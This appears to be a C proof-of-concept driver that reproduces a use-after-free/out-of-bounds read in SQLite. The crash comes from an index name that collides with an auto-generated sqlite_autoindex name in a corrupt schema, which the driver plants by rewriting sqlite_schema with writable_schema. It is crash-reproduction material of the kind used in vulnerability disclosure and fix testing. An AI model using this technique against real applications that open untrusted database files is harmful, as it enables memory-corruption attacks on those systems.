/*
 * SqlAutoGhost — SQLite corrupt-schema autoindex name collision (UAF/OOB read)
 *
 * Real SQLite 3.54.1 amalgamation, compiled twice:
 *   - vulnerable: upstream before Fossil trunk fix 79278f57 (e628951 on GitHub)
 *   - fixed:      same source with the upstream check "no index of this name
 *                 exists already" moved so it also covers auto-generated
 *                 sqlite_autoindex_* names.
 *
 * A schema row creates an explicit index named sqlite_autoindex_comtax_10 on
 * table t0. When the comtax table (ten UNIQUE columns) is parsed, its 10th
 * implicit autoindex wants the same name. sqlite3HashInsert() replaces the
 * colliding idxHash element (it stores the new Index and returns the OLD
 * data); the vulnerable decoder treats that non-NULL return as OOM and frees
 * the just-installed pIndex, leaving the idxHash entry dangling (pTab->pIndex
 * is linked only afterwards). During the same schema-load cleanup, deleteTable
 * looks the index up in idxHash, so sqlite3StrICmp() reads the freed key ->
 * use-after-free / out-of-bounds read.
 *
 * To make the read deterministic without ASan, this driver installs a custom
 * SQLite allocator (SQLITE_CONFIG_MALLOC) that places every allocation at the
 * end of a page followed by a PROT_NONE guard page and mprotects an allocation
 * on free. Any access to a freed / overrun object faults in this process.
 */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>

#include "sqlite3.h"

/* ---------------- guard-page allocator ---------------- */
typedef struct {
  void *base;
  size_t maplen;
  int n;
  int magic;
} Hdr;
#define HDR_MAGIC 0x5347514c

static long PG;

static void *g_malloc(int n) {
  if (n < 0) return 0;
  if (PG == 0) PG = sysconf(_SC_PAGESIZE);
  size_t need = (size_t)n + sizeof(Hdr);
  size_t data = (need + (size_t)PG - 1) / (size_t)PG * (size_t)PG;
  size_t maplen = (size_t)PG + data + (size_t)PG;
  unsigned char *base = mmap(NULL, maplen, PROT_READ | PROT_WRITE,
                             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (base == MAP_FAILED) return 0;
  if (mprotect(base + (size_t)PG + data, (size_t)PG, PROT_NONE) != 0) {
    munmap(base, maplen);
    return 0;
  }
  unsigned char *u = base + (size_t)PG + data - (size_t)n;
  Hdr *h = (Hdr *)(u - sizeof(Hdr));
  h->base = base;
  h->maplen = maplen;
  h->n = n;
  h->magic = HDR_MAGIC;
  return u;
}

static void g_free(void *p) {
  if (!p) return;
  Hdr *h = (Hdr *)((unsigned char *)p - sizeof(Hdr));
  if (h->magic != HDR_MAGIC) { fprintf(stderr, "bad free\n"); abort(); }
  h->magic = 0;
  /* Keep the address reserved and make the whole region inaccessible, so a
   * later use of this pointer faults instead of silently succeeding. */
  mprotect(h->base, h->maplen, PROT_NONE);
}

static void *g_realloc(void *p, int n) {
  if (!p) return g_malloc(n);
  Hdr *h = (Hdr *)((unsigned char *)p - sizeof(Hdr));
  int old = h->n;
  void *q = g_malloc(n);
  if (q && old > 0) memcpy(q, p, (size_t)(old < n ? old : n));
  g_free(p);
  return q;
}

static int g_size(void *p) {
  if (!p) return 0;
  Hdr *h = (Hdr *)((unsigned char *)p - sizeof(Hdr));
  return h->n;
}

static int g_roundup(int n) { return (n + 7) & ~7; }
static int g_init(void *p) { (void)p; return SQLITE_OK; }
static void g_shutdown(void *p) { (void)p; }

static sqlite3_mem_methods g_methods = {
    g_malloc, g_free, g_realloc, g_size, g_roundup, g_init, g_shutdown, 0};

/* ---------------- driver ---------------- */
static int exec_sql(sqlite3 *db, const char *sql, int quiet) {
  char *err = 0;
  int rc = sqlite3_exec(db, sql, 0, 0, &err);
  if (rc != SQLITE_OK) {
    if (!quiet)
      printf("    [sql rc=%d] %s\n", rc, err ? err : sqlite3_errmsg(db));
    sqlite3_free(err);
  }
  return rc;
}

int main(void) {
  sqlite3 *db = 0;
  int rc;

  setvbuf(stdout, NULL, _IONBF, 0);

  if (sqlite3_config(SQLITE_CONFIG_MALLOC, &g_methods) != SQLITE_OK) {
    printf("config malloc failed\n");
    return 2;
  }
  sqlite3_config(SQLITE_CONFIG_LOOKASIDE, 0, 0);
  if (sqlite3_initialize() != SQLITE_OK) {
    printf("init failed\n");
    return 2;
  }
  rc = sqlite3_open(":memory:", &db);
  if (rc != SQLITE_OK) return 2;
  sqlite3_db_config(db, SQLITE_DBCONFIG_LOOKASIDE, 0, 0, 0);
  sqlite3_db_config(db, SQLITE_DBCONFIG_DEFENSIVE, 0, 0);

  printf("[*] building a corrupt schema with an sqlite_autoindex_* collision\n");
  exec_sql(db, "CREATE TABLE t0(x)", 0);
  exec_sql(db, "CREATE INDEX i0 ON t0(x)", 0);
  exec_sql(db,
           "CREATE TABLE comtax(c1 UNIQUE, c2 UNIQUE, c3 UNIQUE, c4 UNIQUE,"
           " c5 UNIQUE, c6 UNIQUE, c7 UNIQUE, c8 UNIQUE, c9 UNIQUE,"
           " c10 UNIQUE)",
           0);
  exec_sql(db, "PRAGMA writable_schema=ON", 0);
  exec_sql(db,
           "UPDATE sqlite_schema SET name='sqlite_autoindex_comtax_10',"
           " sql='CREATE INDEX sqlite_autoindex_comtax_10 ON t0(x)'"
           " WHERE name='i0'",
           0);

  printf("[*] reloading the corrupt schema and querying comtax\n");
  exec_sql(db, "PRAGMA writable_schema=RESET", 1);

  sqlite3_stmt *st = 0;
  rc = sqlite3_prepare_v2(db, "SELECT * FROM comtax", -1, &st, 0);
  if (rc == SQLITE_OK) {
    while ((rc = sqlite3_step(st)) == SQLITE_ROW) {
    }
    printf("    [query finished rc=%d]\n", rc);
    sqlite3_finalize(st);
  } else {
    printf("    [prepare rejected rc=%d: %s]\n", rc, sqlite3_errmsg(db));
  }

  sqlite3_close(db);
  printf("NO-CRASH: process survived\n");
  return 0;
}
